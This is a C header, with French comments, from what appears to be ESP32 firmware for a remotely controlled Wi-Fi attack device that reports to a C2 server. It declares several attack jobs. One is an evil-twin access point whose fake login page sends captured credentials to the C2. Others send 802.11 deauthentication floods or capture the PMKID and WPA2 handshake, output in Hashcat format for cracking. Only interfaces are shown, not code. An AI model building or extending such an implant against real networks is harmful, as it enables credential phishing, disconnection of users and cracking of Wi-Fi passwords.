#pragma once
#include <stdbool.h>
#include <stdint.h>
#include "esp_err.h"

// F15 : travaux prêts à l'emploi soumis à l'arbitre radio (components/control/radio.c).
// Chaque travail rend la radio au scan à son retour (l'arbitre force WIFI_MODE_STA).

// Evil twin : SoftAP ouvert clonant le SSID fourni, page de connexion factice qui remonte
// les identifiants soumis au C2. Durée dur_s (0 = MAINT_TIMEOUT_S). Avec `nat`, le SoftAP sert
// aussi de passerelle vers la 4G (NAPT lwIP + DNS amont annoncé par DHCP).
esp_err_t job_submit_evil(const char *ssid, uint32_t dur_s, bool nat);

// Deauth : rafales de désauthentification 802.11 vers le BSSID ciblé, sur son canal.
// `bssid` au format aa:bb:cc:dd:ee:ff ; `dur_s` borné à DEAUTH_MAX_S.
esp_err_t job_submit_deauth(const char *bssid, const char *client, uint32_t channel, uint32_t dur_s);

// PMKID : association WPA2 avec un mot de passe factice puis lecture du PMKID dans
// l'EAPOL M1 (canal de l'AP, mode promiscuous filtré sur le BSSID). Le résultat
// (ligne Hashcat 22000 « WPA*01*… ») est publié sur ecole/<id>/ack avec cmd:pmkid.
// `bssid` au format aa:bb:cc:dd:ee:ff ; `ssid` en clair ; `timeout_s` borné à PMKID_TIMEOUT_MAX_S.
esp_err_t job_submit_pmkid(const char *bssid, const char *ssid, uint32_t channel, uint32_t timeout_s);

// Handshake : capture d'une paire WPA2 M1+M2 sur le canal du BSSID ciblé (rafales de deauth,
// écoute promiscuous) et publication du résultat au format Hashcat 22000 (« WPA*02*… ») sur ack
// avec cmd:handshake.
// `ssid` (1 à 32 octets) et `bssid` au format aa:bb:cc:dd:ee:ff ; `timeout_s` borné à HANDSHAKE_MAX_S.
esp_err_t job_submit_handshake(const char *bssid, const char *ssid, uint32_t channel, uint32_t timeout_s);

// Capture WPA2 unifiée : PMKID d'abord pendant PMKID_PHASE_S (association factice, aucun client
// coupé), puis repli automatique sur la paire M1+M2 dans la même fenêtre d'écoute (deauth).
// Le premier hash valide est publié sur ack avec cmd:pmkid (WPA*01*) ou cmd:handshake (WPA*02*).
// `timeout_s` borné à CAPTURE_MAX_S (0 = CAPTURE_TIMEOUT_S).
esp_err_t job_submit_capture(const char *bssid, const char *ssid, uint32_t channel, uint32_t timeout_s);

// Pause : tient la radio au repos jusqu'à la commande resume (radio_stop_current()).
esp_err_t job_submit_pause(void);

// STA : connecte le boîtier à un réseau fourni (SSID + mot de passe, "" = ouvert).
esp_err_t job_submit_sta(const char *ssid, const char *pass, uint32_t timeout_s);
